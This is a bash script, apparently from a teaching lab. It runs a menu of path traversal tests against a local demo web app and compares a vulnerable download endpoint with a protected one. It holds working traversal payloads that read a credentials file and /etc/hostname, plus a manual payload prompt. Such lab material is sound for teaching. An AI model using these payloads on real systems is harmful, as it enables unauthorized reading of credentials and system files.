#!/bin/bash

# Path Traversal Attack Lab - Attacker Toolkit
# This script demonstrates path traversal vulnerabilities

TARGET="${TARGET_URL:-http://localhost:3000}"
OUTPUT_DIR="/tools/output"

echo "==============================================="
echo "🎓 Path Traversal Attack Learning Lab"
echo "==============================================="
echo "Target: $TARGET"
echo "Output Directory: $OUTPUT_DIR"
echo ""

# Function to test vulnerability
test_path_traversal() {
    local endpoint=$1
    local payload=$2
    local description=$3
    
    echo ""
    echo "─────────────────────────────────────────────"
    echo "🎯 Test: $description"
    echo "─────────────────────────────────────────────"
    echo "Endpoint: $endpoint"
    echo "Payload: $payload"
    echo ""
    
    FULL_URL="$TARGET$endpoint?file=$(echo -n "$payload" | sed 's/ /%20/g')"
    echo "Full URL: $FULL_URL"
    echo ""
    echo "Response:"
    
    curl -s "$FULL_URL" | jq '.' 2>/dev/null || curl -s "$FULL_URL"
}

# Show menu
show_menu() {
    echo ""
    echo "Available Tests:"
    echo "─────────────────────────────────────────────"
    echo "1. Test: Read public welcome.txt (safe)"
    echo "2. Attack: Read credentials.txt (vulnerable)"
    echo "3. Attack: Read system hostname (vulnerable)"
    echo "4. Compare: Safe endpoint vs Vulnerable"
    echo "5. Run all attacks and save report"
    echo "6. Help - Show endpoints"
    echo "7. Manual test (enter custom payload)"
    echo "0. Exit"
    echo ""
    echo "Choose an option [0-7]: "
}

# Test 1: Read public file (safe)
test_1() {
    test_path_traversal "/download" "public/welcome.txt" "Read public welcome.txt (should work)"
}

# Test 2: Path traversal attack (read credentials)
test_2() {
    test_path_traversal "/download" "../sensitive/credentials.txt" "Path Traversal Attack - Read credentials.txt"
}

# Test 3: Advanced path traversal (read system file)
test_3() {
    test_path_traversal "/download" "../../etc/hostname" "Advanced Attack - Read system hostname"
}

# Test 4: Compare secure vs vulnerable
test_4() {
    echo ""
    echo "═══════════════════════════════════════════════"
    echo "Comparing Vulnerable vs Secure Endpoint"
    echo "═══════════════════════════════════════════════"
    
    echo ""
    echo "1️⃣  VULNERABLE Endpoint - Try Path Traversal:"
    test_path_traversal "/download" "../sensitive/credentials.txt" "Vulnerable - Path Traversal Attack"
    
    echo ""
    echo ""
    echo "2️⃣  SECURE Endpoint - Same Attack Blocked:"
    test_path_traversal "/download-safe" "../sensitive/credentials.txt" "Secure - Protection Active"
}

# Test 5: Generate report
test_5() {
    echo ""
    echo "═══════════════════════════════════════════════"
    echo "Generating Attack Report..."
    echo "═══════════════════════════════════════════════"
    
    REPORT_FILE="$OUTPUT_DIR/attack_report_$(date +%s).txt"
    
    {
        echo "Path Traversal Attack Lab - Report"
        echo "Generated: $(date)"
        echo "Target: $TARGET"
        echo ""
        echo "══════════════════════════════════════════"
        echo "Attack 1: Read Public File"
        echo "══════════════════════════════════════"
        curl -s "$TARGET/download?file=public/welcome.txt" | jq '.' 2>/dev/null || curl -s "$TARGET/download?file=public/welcome.txt"
        
        echo ""
        echo ""
        echo "══════════════════════════════════════════"
        echo "Attack 2: Path Traversal - Read Credentials"
        echo "══════════════════════════════════════"
        curl -s "$TARGET/download?file=../sensitive/credentials.txt" | jq '.' 2>/dev/null || curl -s "$TARGET/download?file=../sensitive/credentials.txt"
        
        echo ""
        echo ""
        echo "══════════════════════════════════════════"
        echo "Attack 3: Secure Endpoint - Blocked"
        echo "══════════════════════════════════════"
        curl -s "$TARGET/download-safe?file=../sensitive/credentials.txt" | jq '.' 2>/dev/null || curl -s "$TARGET/download-safe?file=../sensitive/credentials.txt"
        
    } > "$REPORT_FILE"
    
    echo "✅ Report saved to: $REPORT_FILE"
    cat "$REPORT_FILE"
}

# Help
test_help() {
    echo ""
    echo "Available Endpoints:"
    echo "───────────────────"
    curl -s "$TARGET/info" | jq '.' 2>/dev/null || curl -s "$TARGET/info"
}

# Manual test
test_manual() {
    echo ""
    read -p "Enter endpoint [/download or /download-safe]: " endpoint
    read -p "Enter file payload (e.g., ../sensitive/credentials.txt): " payload
    test_path_traversal "$endpoint" "$payload" "Custom Manual Test"
}

# Main loop
while true; do
    show_menu
    read -r choice
    
    case $choice in
        1) test_1 ;;
        2) test_2 ;;
        3) test_3 ;;
        4) test_4 ;;
        5) test_5 ;;
        6) test_help ;;
        7) test_manual ;;
        0) echo "Goodbye! 👋"; exit 0 ;;
        *) echo "❌ Invalid option. Please try again." ;;
    esac
done
